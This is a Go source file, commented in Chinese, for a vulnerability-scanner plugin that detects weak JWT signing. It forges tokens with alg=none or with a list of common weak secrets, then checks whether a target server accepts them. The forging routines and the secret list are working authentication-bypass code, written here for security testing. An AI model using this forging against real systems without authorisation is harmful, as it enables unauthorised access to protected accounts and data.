// jwt_weak_sign.go 实现 JWT 弱签名 / 算法绕过检测插件。
//
// 检测原理:
//  1. 发送请求并从响应体/Set-Cookie/Authorization 回显中提取 JWT;
//  2. 解析 JWT Header,检查 alg 字段是否为 "none" 或空;
//  3. 用 alg=none 重签 JWT(空签名)再次请求受保护接口,
//     若服务端接受(状态码与原请求一致),则判定存在 none 算法绕过;
//  4. 用弱密钥 "secret" 重签 HS256/HS384/HS512 JWT,
//     若服务端接受则判定为弱密钥漏洞。
//
// 不使用第三方 JWT 库,仅依赖标准库 crypto/hmac + encoding/json + encoding/base64。
package plugins

import (
	"crypto/hmac"
	"crypto/sha256"
	"crypto/sha512"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"hash"
	"net/http"
	"regexp"
	"strings"

	"shadowless/backend/core/scanner"
	"shadowless/backend/types"
)

// JWTWeakSignPlugin 是 JWT 弱签名检测插件。
type JWTWeakSignPlugin struct{}

// jwtWeakSecrets 是尝试的常见弱密钥列表。
var jwtWeakSecrets = []string{
	"", "secret", "password", "123456", "admin", "key",
	"jwt", "jwt-secret", "your-256-bit-secret",
	"changeit", "default", "test", "root",
}

// jwtRegex 匹配 JWT 形态(三段 base64url 用 . 分隔,header 至少 8 字符)。
var jwtRegex = regexp.MustCompile(`eyJ[A-Za-z0-9_-]{8,}\.eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]*`)

// jwtAcceptedStatus 判断状态码是否视为"接受"(2xx)。
func jwtAcceptedStatus(code int) bool { return code >= 200 && code < 300 }

// init 注册 JWT 弱签名插件。
func init() {
	Register(&JWTWeakSignPlugin{})
}

// Name 返回插件唯一名称。
func (p *JWTWeakSignPlugin) Name() string { return "jwt-weak-sign" }

// Description 返回插件的可读描述。
func (p *JWTWeakSignPlugin) Description() string {
	return "解析 JWT,检查是否使用 none 算法,并尝试用 none 算法与弱密钥重签访问受保护接口。"
}

// Category 返回插件分类。
func (p *JWTWeakSignPlugin) Category() string { return "JWT" }

// Severity 返回默认严重等级。
func (p *JWTWeakSignPlugin) Severity() types.Severity { return types.SeverityHigh }

// SupportedServices 返回支持的服务列表。
func (p *JWTWeakSignPlugin) SupportedServices() []string { return []string{"http", "https"} }

// Check 对当前目标执行 JWT 弱签名检测。
func (p *JWTWeakSignPlugin) Check(ctx *scanner.ScanContext) ([]types.Vulnerability, error) {
	if !supportsHTTP(ctx) {
		return nil, nil
	}
	// 基线请求:不带任何 Authorization 头,观察响应是否包含 JWT。
	headers := map[string]string{"Accept": "application/json,text/html;q=0.9"}
	resp, body, err := sendRequest(ctx, http.MethodGet, ctx.URL, "", headers)
	if err != nil {
		logDebug(ctx, p.Name(), fmt.Sprintf("基线请求失败: %v", err))
		return nil, nil
	}
	tokens := p.extractTokens(resp, body)
	if len(tokens) == 0 {
		logDebug(ctx, p.Name(), "未在响应中发现 JWT,跳过")
		return nil, nil
	}

	var vulns []types.Vulnerability
	seen := make(map[string]bool)

	for _, token := range tokens {
		if ctx.IsCancelled() {
			break
		}
		header, payload, err := p.parseJWT(token)
		if err != nil {
			logDebug(ctx, p.Name(), fmt.Sprintf("JWT 解析失败: %v", err))
			continue
		}
		alg := strings.ToLower(strings.TrimSpace(header.Algorithm))
		// 1. alg=none / 空 → 直接报告。
		if alg == "none" || alg == "" {
			evidence := fmt.Sprintf("JWT Header alg=%q,无签名保护;payload=%s",
				header.Algorithm, truncateString(payload, 200))
			vulns = append(vulns, newVuln(ctx, p.Name(),
				"JWT 使用 none 算法(无签名)",
				"目标 JWT 头部声明使用 none 算法,无任何签名保护,任何攻击者可伪造任意 payload 而被服务端接受。",
				evidence,
				"Authorization: Bearer "+token,
				truncateString(body, 200),
				"强制使用 RS256/ES256 等非对称算法或强 HMAC;服务端必须显式拒绝 none 算法;按白名单校验 alg 字段。",
				types.SeverityHigh))
			continue
		}
		// 2. 尝试用 none 算法重签。
		forgedNone, _ := p.forgeNone(header, payload)
		if forgedNone != "" {
			ok, code, fbody := p.probe(ctx, forgedNone)
			if ok {
				sig := "none|" + header.Algorithm
				if seen[sig] {
					continue
				}
				seen[sig] = true
				evidence := fmt.Sprintf("将 JWT 改为 alg=none 重签后请求被接受(状态码 %d);原 alg=%q。响应片段: %s",
					code, header.Algorithm, truncateString(fbody, 200))
				vulns = append(vulns, newVuln(ctx, p.Name(),
					"JWT none 算法绕过",
					"服务端在 alg=none 时跳过签名校验,攻击者可伪造任意 payload 访问受保护资源。",
					evidence,
					"Authorization: Bearer "+forgedNone,
					truncateString(fbody, 200),
					"服务端必须显式拒绝 alg=none;按白名单校验 alg 字段;使用强非对称或 HMAC 算法。",
					types.SeverityCritical))
				continue
			}
		}
		// 3. 尝试用弱密钥重签(仅对 HS* 算法有意义,但其他算法也尝试一次)。
		for _, secret := range jwtWeakSecrets {
			if ctx.IsCancelled() {
				break
			}
			forged, err := p.forgeHMAC(header, payload, secret)
			if err != nil || forged == "" {
				continue
			}
			ok, code, fbody := p.probe(ctx, forged)
			if !ok {
				continue
			}
			sig := "weak|" + secret
			if seen[sig] {
				continue
			}
			seen[sig] = true
			evidence := fmt.Sprintf("使用弱密钥 %q 重签 JWT 后请求被接受(状态码 %d);原 alg=%q。响应片段: %s",
				secret, code, header.Algorithm, truncateString(fbody, 200))
			vulns = append(vulns, newVuln(ctx, p.Name(),
				"JWT 弱密钥签名",
				"服务端使用弱密钥校验 JWT 签名,攻击者可枚举或猜测密钥后伪造任意 payload。",
				evidence,
				"Authorization: Bearer "+forged,
				truncateString(fbody, 200),
				"使用足够长(>=32 字节)的高熵随机密钥;密钥不得硬编码或写入版本控制;使用非对称算法 RS256/ES256 替代 HMAC。",
				types.SeverityHigh))
			break
		}
	}
	return vulns, nil
}

// jwtHeader 是 JWT 头部字段。
type jwtHeader struct {
	Algorithm string `json:"alg"`
	Type      string `json:"typ"`
	Kid       string `json:"kid,omitempty"`
}

// parseJWT 解析 JWT 三段,返回 header、原始 payload JSON(未验证签名)。
func (p *JWTWeakSignPlugin) parseJWT(token string) (jwtHeader, string, error) {
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return jwtHeader{}, "", fmt.Errorf("invalid jwt: %d parts", len(parts))
	}
	headerBytes, err := jwtBase64Decode(parts[0])
	if err != nil {
		return jwtHeader{}, "", fmt.Errorf("decode header: %w", err)
	}
	var header jwtHeader
	if err := json.Unmarshal(headerBytes, &header); err != nil {
		return jwtHeader{}, "", fmt.Errorf("parse header: %w", err)
	}
	payloadBytes, err := jwtBase64Decode(parts[1])
	if err != nil {
		return jwtHeader{}, "", fmt.Errorf("decode payload: %w", err)
	}
	return header, string(payloadBytes), nil
}

// forgeNone 构造 alg=none 的无签名 JWT,保留原 payload。
func (p *JWTWeakSignPlugin) forgeNone(orig jwtHeader, payload string) (string, error) {
	header := jwtHeader{Algorithm: "none", Type: orig.Type}
	if header.Type == "" {
		header.Type = "JWT"
	}
	headerJSON, _ := json.Marshal(header)
	encHeader := jwtBase64Encode(headerJSON)
	encPayload := jwtBase64Encode([]byte(payload))
	return encHeader + "." + encPayload + ".", nil
}

// forgeHMAC 使用指定密钥重签 JWT(强制 alg=HS256/HS384/HS512)。
// 仅当原 alg 为 HS* 时尝试相同算法;否则默认使用 HS256。
func (p *JWTWeakSignPlugin) forgeHMAC(orig jwtHeader, payload, secret string) (string, error) {
	alg := strings.ToUpper(strings.TrimSpace(orig.Algorithm))
	if !strings.HasPrefix(alg, "HS") {
		alg = "HS256"
	}
	header := jwtHeader{Algorithm: alg, Type: orig.Type}
	if header.Type == "" {
		header.Type = "JWT"
	}
	headerJSON, _ := json.Marshal(header)
	encHeader := jwtBase64Encode(headerJSON)
	encPayload := jwtBase64Encode([]byte(payload))
	signingInput := encHeader + "." + encPayload
	mac := hmacSHAByAlg(alg, []byte(secret), []byte(signingInput))
	encSig := jwtBase64Encode(mac)
	return signingInput + "." + encSig, nil
}

// probe 用伪造的 JWT 发送请求,返回是否被接受及响应内容。
// 通过 Authorization 头与 Cookie 双通道注入,提高命中率。
// 若基线(无 Authorization)请求即被授权(2xx 且响应无未授权提示),
// 视为接口不要求认证,无法通过伪造 token 判定,返回 false。
func (p *JWTWeakSignPlugin) probe(ctx *scanner.ScanContext, token string) (bool, int, string) {
	baselineHeaders := map[string]string{"Accept": "application/json,text/html;q=0.9"}
	baseResp, baseBody, baseErr := sendRequest(ctx, http.MethodGet, ctx.URL, "", baselineHeaders)
	if baseErr != nil {
		return false, 0, ""
	}
	// 基线即 200 且响应无未授权提示 → 接口不要求认证,无法判定。
	if jwtAcceptedStatus(baseResp.StatusCode) && baseBody != "" && !p.looksUnauthorized(baseBody) {
		return false, 0, ""
	}
	authHeaders := map[string]string{
		"Accept":        "application/json,text/html;q=0.9",
		"Authorization": "Bearer " + token,
		"Cookie":        "access_token=" + token + "; token=" + token,
	}
	resp, body, err := sendRequest(ctx, http.MethodGet, ctx.URL, "", authHeaders)
	if err != nil {
		return false, 0, ""
	}
	if !jwtAcceptedStatus(resp.StatusCode) {
		return false, resp.StatusCode, body
	}
	if p.looksUnauthorized(body) {
		return false, resp.StatusCode, body
	}
	return true, resp.StatusCode, body
}

// looksUnauthorized 粗略判断响应体是否提示未授权(401/403/unauthorized/forbidden)。
func (p *JWTWeakSignPlugin) looksUnauthorized(body string) bool {
	lower := strings.ToLower(body)
	keywords := []string{
		`"unauthorized"`, "unauthorized", "401",
		`"forbidden"`, "forbidden", "403",
		`"error":"invalid token"`, "invalid token", "token expired",
		`"error":"token"`, "authentication required", "not authenticated",
	}
	return containsAnyFold(lower, keywords)
}

// extractTokens 从响应体与 Set-Cookie 中提取 JWT。
func (p *JWTWeakSignPlugin) extractTokens(resp *http.Response, body string) []string {
	var out []string
	seen := make(map[string]bool)
	if matches := jwtRegex.FindAllString(body, -1); len(matches) > 0 {
		for _, m := range matches {
			if !seen[m] {
				seen[m] = true
				out = append(out, m)
			}
		}
	}
	if resp != nil {
		for _, c := range resp.Header["Set-Cookie"] {
			for _, m := range jwtRegex.FindAllString(c, -1) {
				if !seen[m] {
					seen[m] = true
					out = append(out, m)
				}
			}
		}
	}
	return out
}

// jwtBase64Decode 解码 JWT 中的 base64url(无 padding)字符串。
func jwtBase64Decode(s string) ([]byte, error) {
	if pad := len(s) % 4; pad != 0 {
		s += strings.Repeat("=", 4-pad)
	}
	return base64.URLEncoding.DecodeString(s)
}

// jwtBase64Encode 将字节进行 base64url 编码并去除尾部 =。
func jwtBase64Encode(data []byte) string {
	return strings.TrimRight(base64.URLEncoding.EncodeToString(data), "=")
}

// hmacSHAByAlg 根据算法名返回对应 HMAC 计算结果。
func hmacSHAByAlg(alg string, key, data []byte) []byte {
	var h func() hash.Hash
	switch alg {
	case "HS256":
		h = sha256.New
	case "HS384":
		h = sha512.New384
	case "HS512":
		h = sha512.New
	default:
		h = sha256.New
	}
	mac := hmac.New(h, key)
	mac.Write(data)
	return mac.Sum(nil)
}
